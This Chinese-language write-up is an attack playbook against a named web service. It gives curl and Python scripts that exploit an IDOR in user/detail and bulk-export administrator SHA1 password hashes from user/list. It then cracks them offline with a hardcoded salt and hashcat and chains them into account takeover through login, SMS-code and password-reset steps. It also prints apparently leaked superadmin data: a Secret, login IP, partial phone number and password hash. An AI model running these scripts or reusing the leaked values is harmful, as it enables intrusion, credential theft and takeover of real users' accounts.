# apiphp.keledge.com：user/detail 对象级鉴权缺失 + user/list 管理员口令哈希批量导出

## 0. 一句话链路

任意 **UserType=1 管理员 AccessToken**（不是超管）→ `GET /v1/api/user/detail?id=<任意UserId>` 回显该用户完整记录（手机号 / Secret / RealName / 最近登录 IP+时间 / Email），`id=9999` 即平台唯一超级管理员 → `GET /v1/api/user/list?isAdmin=1` 分页导出全站 **1636** 个管理员（`adminPlat=1` → 83 个平台管理员）的 `Password` SHA1 → 用已知硬编码盐 `fnmHKR36#%^f3B&￥#%` 离线做凭据复用验证。

## 1. 前置条件

- 一个有效 `accessToken`，账号 **UserType=1**（普通后台管理员即可，**不需要超管**）。
  获取方式见同产品条目 id=638（`<NickName>123456` 弱凭据 + `/v1/api/userinfo/login type=1`）。
- `deviceToken` 任意 UUID 形式字符串即可，例如 `11111111-1111-1111-1111-111111111111`。
- GET 请求时公共参数放 query 即可；POST 时放 form body。
- 缺 `deviceToken` → `Code:14 缺少参数:DeviceToken`；缺 `AppId` → `Code:14 缺少参数:AppId`（AppId 取 1/6/7/12/63 实测均可过）。

## 2. 打点一：user/detail 读任意用户（对象级鉴权缺失 / IDOR）

```bash
T=<管理员AccessToken>
D=11111111-1111-1111-1111-111111111111

# 唯一超级管理员（UserType=0）
curl -sk "https://apiphp.keledge.com/v1/api/user/detail?id=9999&accessToken=$T&deviceToken=$D"
```

命中判据（HTTP 200 且）：

```json
{"Success":true,"Code":200,
 "Data":{"Id":9999,"NickName":"admin","RealName":"管理员","UserType":0,
         "MobileNumber":"15181xxxxxx","Secret":"2&VEV3nD3Zg_6wor",
         "Email":"","CreateTime":"2017-10-19 ...",
         "LastLoginTime":"2026-11-12 14:28:56","LastLoginIp":"106.39.141.35"}}
```

成立性判定（两步即可定性，别只看一个 id）：

1. 用 `id=<自己的 Id>` 与 `id=<他人 Id>` 各请求一次 → **两者都 200 且返回不同用户**，说明没有按当前会话做对象级校验。
2. 敏感字段齐全：`MobileNumber` 11 位、`Secret` 非空、`LastLoginIp/LastLoginTime` 有值。

受控遍历（先小样本，确认 id 空间）：

```python
import json, time, urllib.request, ssl, urllib.parse
BASE = "https://apiphp.keledge.com/v1/api/user/detail"
T = "<管理员AccessToken>"; D = "11111111-1111-1111-1111-111111111111"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
def get(uid):
    q = urllib.parse.urlencode({"id": uid, "accessToken": T, "deviceToken": D})
    req = urllib.request.Request(BASE + "?" + q, headers={"User-Agent": "Mozilla/5.0"})
    return json.loads(urllib.request.urlopen(req, timeout=20, context=ctx).read().decode())
hit = []
for uid in list(range(1, 60)) + [9999, 274258008]:
    try:
        r = get(uid)
        if r.get("Success") and r.get("Data"):
            d = r["Data"]
            hit.append({k: d.get(k) for k in ("Id","NickName","UserType","MobileNumber","Secret","LastLoginIp","LastLoginTime")})
    except Exception as e:
        print(uid, "ERR", e)
    time.sleep(0.3)
print(len(hit)); print(json.dumps(hit, ensure_ascii=False, indent=1))
```

注意：`Id` 是自增型大整数，实测 Id=9999 这类早期账号存在；不要盲扫大区间，先用已知 Id（log/list 的 `RelatedUserId`、message/list 的 `ToUserId`、订单/合同的 `UserId`）做定向读取更省事且不触发风控。

## 3. 打点二：user/list 批量导出管理员口令 SHA1

```bash
# 83 个平台管理员（adminPlat=1）
curl -sk "https://apiphp.keledge.com/v1/api/user/list?isAdmin=1&adminPlat=1&ps=100&cp=1&accessToken=$T&deviceToken=$D"

# 全站 1636 个管理员
curl -sk "https://apiphp.keledge.com/v1/api/user/list?isAdmin=1&ps=100&cp=1&accessToken=$T&deviceToken=$D"
```

判据：`Success:true` + `Data.RecordCount`（83 / 1636）+ `ItemList[]` 每条含 `Password`（40 位大写 hex = SHA1）与 `NickName`、`UserType`、`OrganizationId`。

翻页导出脚本：

```python
import json, time, urllib.request, ssl, urllib.parse
T = "<管理员AccessToken>"; D = "11111111-1111-1111-1111-111111111111"
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
def page(cp, ps=100, extra=None):
    p = {"isAdmin": "1", "ps": str(ps), "cp": str(cp), "accessToken": T, "deviceToken": D}
    if extra: p.update(extra)
    req = urllib.request.Request("https://apiphp.keledge.com/v1/api/user/list?" + urllib.parse.urlencode(p),
                                 headers={"User-Agent": "Mozilla/5.0"})
    return json.loads(urllib.request.urlopen(req, timeout=25, context=ctx).read().decode())
out, cp, total = [], 1, None
while True:
    r = page(cp); d = r.get("Data") or {}
    total = d.get("RecordCount", total)
    items = d.get("ItemList") or []
    if not items: break
    out += [{k: i.get(k) for k in ("Id","NickName","UserType","OrganizationId","Password")} for i in items]
    if total and len(out) >= int(total): break
    cp += 1; time.sleep(0.5)
print("total", total, "got", len(out))
with open("admins.json", "w", encoding="utf-8") as f: json.dump(out, f, ensure_ascii=False, indent=1)
for i in out:
    if i["UserType"] == 0: print("SUPERADMIN:", i)
```

## 4. 哈希算法：SHA1(明文 + 硬编码盐)

盐：`fnmHKR36#%^f3B&￥#%`（注意结尾是全角 `￥`，不是半角 `¥`；同盐亦见于该站前端 JS 与 DCD 发行平台，见条目 id=587）。该盐同时被前端用于登录前对明文口令做预哈希，故可确认服务端落库即此形态。

自校验（必做，先证算法再谈离线验证）：

```bash
python3 -c "import hashlib;print(hashlib.sha1(('123456'+'fnmHKR36#%^f3B&￥#%').encode()).hexdigest().upper())"
# E7D78BA3F326E51B2322E2E1B4544D6B3C4C4779
# 与 user/list 中弱口令账号的 Password 字段一致 → 算法确认
```

离线凭据复用验证（hashcat，`-m 110` = sha1($pass.$salt)）：

```bash
printf '%s:%s\n' 'C522B73E6B1756DF48CC3985520B7512178DBD81' 'fnmHKR36#%^f3B&￥#%' > h.txt
hashcat -m 110 h.txt wordlist.txt -O --encoding-from=utf-8 --encoding-to=utf-8
# 判据：status= Cracked，plain 即该管理员的登录口令
```

若 `-m 110` 全部不中，补测**小写化**变体（前端 DCD 侧实现为 `sha1(password.toLowerCase()+salt)`）：
把 dict 全部转小写后重跑，或用规则 `-r` 生成 lowercase 变体。

实测边界（如实记录，别夸大）：超管 `Id=9999` 的哈希 `C522B73E...` 在约 3000 万候选字典下**未命中**，说明其口令不在常见弱口令库；价值在于 **1636 条管理员哈希**可并行长期验证，而非单点爆破。

## 5. 拿到口令/字段后怎么用（验证闭环）

1. 命中口令 → `POST /v1/api/userinfo/login`（`account=<NickName>&password=<明文>&type=1&deviceToken=<uuid>&AppId=1`）→ `Data.UserType=1` + `ExtendData.AccessToken` 即管理员登录成功（同产品条目 id=638 有完整判据）。
2. 命中超管（`UserType=0`）→ 该账号体系下即可读角色/权限/合同/日志全表。
3. `MobileNumber` → 该站 `/v1/api/sms/create`（type=3）+ `/v1/api/sms/list` 明文读码链（条目 id=542）可直接验证码登录，无需口令。
4. `Secret` 常被用作二次校验/找回口令的校验因子，优先拿去做其他找回流程的绕过验证。

## 6. 失败时的常见原因

| 回显 | 原因 / 处理 |
|---|---|
| `Code:35 您无权访问，请联系系统管理员！` | 当前 token 是普通读者（UserType≠1）。先用 id=638 链提权到管理员 token |
| `Code:34 请登录` | 未带 `accessToken` 或 token 已失效（换 IP/会话过期会掉），重新登录取 |
| `Code:14 缺少参数:DeviceToken` / `:AppId` | 补 `deviceToken`（UUID 形式）与 `AppId`（1/6/7/12/63 均可） |
| `{"Success":false,"Code":..}` 且 Data 为空 | 该 id 不存在；`user/detail` 先确认目标 Id 真实存在（从 log/list、message/list、order/detail 取） |
| `user/list` 返回 `RecordCount:0` | 漏了 `isAdmin=1`；只要 `adminPlat=1` 时条数变 83，说明该参数是平台管理员维度过滤 |
| `ps` 调大后仍只回 20/50 条 | 服务端有单页上限，按 `cp` 翻页；`cp` 超总页数返回空 ItemList |
| 哈希离线不中 | 先做第 4 节自校验；盐里的 `￥` 编码错（半角/全角、UTF-8 vs GBK）是最常见原因 |

## 7. 判重与关联

- 与 id=638 的区别：638 是**取得管理员 token 的路径**（弱凭据接管），本条是**拿到 token 之后的两处访问控制缺陷**（detail 无对象级鉴权 + list 回显口令哈希）。两条可串联使用。
- 与 id=587 的区别：587 是 DCD 出版社后台的默认弱口令登录面，仅共享同一硬编码盐；本条是 apiphp 用户接口的数据泄露面。
- 与本条最接近的通用套路是 id=31（受控批量导出用户档案 + 弱口令反查），可直接互换脚本骨架。